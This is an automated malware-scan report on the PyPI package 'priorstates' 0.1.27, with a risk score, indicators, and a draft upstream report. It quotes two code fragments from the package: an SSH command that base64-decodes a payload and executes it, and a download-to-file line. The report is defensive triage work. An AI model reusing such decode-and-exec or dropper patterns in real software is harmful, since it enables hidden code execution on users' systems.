# Suspicious package report: `priorstates` 0.1.27 (pypi)

> Generated automatically by PkgWatch from static analysis. The package was **not** installed or executed. This is a lead for human review, not a verdict: false positives happen.

| | |
|---|---|
| Package | `priorstates` |
| Version | `0.1.27` |
| Ecosystem | pypi |
| Risk score | 84 / 100 (high) |
| Published | 2026-12-22T03:31:12Z |
| Scanned | 2026-12-22T23:55:17Z |
| Registry page | https://pypi.org/project/priorstates/0.1.27/ |

## Indicators

- **obfuscation** (high, +45): Code decodes or unpacks a hidden payload and executes it. (in 2 files)

  Evidence in `priorstates/cli.py`:

  ```text
  SSH + [host, f"python3 -c \"import base64;exec(base64.b64decode('{b64}').decode())\""],
  ```

- **binary-dropper** (medium, +35): Code downloads a file and then executes it or marks it executable.

  Evidence in `priorstates/cli.py`:

  ```text
  with urllib.request.urlopen(req, timeout=180) as r, open(dest, "wb") as f:
  ```

- **sparse-metadata** (info, +4): Missing or placeholder repository URL.

## Suggested text for an upstream report

The pypi package `priorstates` version `0.1.27` shows indicators consistent with a supply-chain attack. Static analysis (no execution) found:

- Code decodes or unpacks a hidden payload and executes it. (in 2 files)
- Code downloads a file and then executes it or marks it executable.
- Missing or placeholder repository URL.

Please review the package and remove it if it violates registry policy.

## Before forwarding

1. Open the registry page and read the flagged files yourself.
2. Confirm the behaviour is not a legitimate feature of the package.
3. If it holds up, report it via the "Report project as malware" link on the project page, or security@pypi.org.
4. If it does not, record it here: https://github.com/abidranesh/typosquat_-_mal_package_tracker/issues/new?template=false-positive.yml&labels=false-positive&title=False%20positive%3A%20pypi%2Fpriorstates%400.1.27&package=pypi%2Fpriorstates%400.1.27
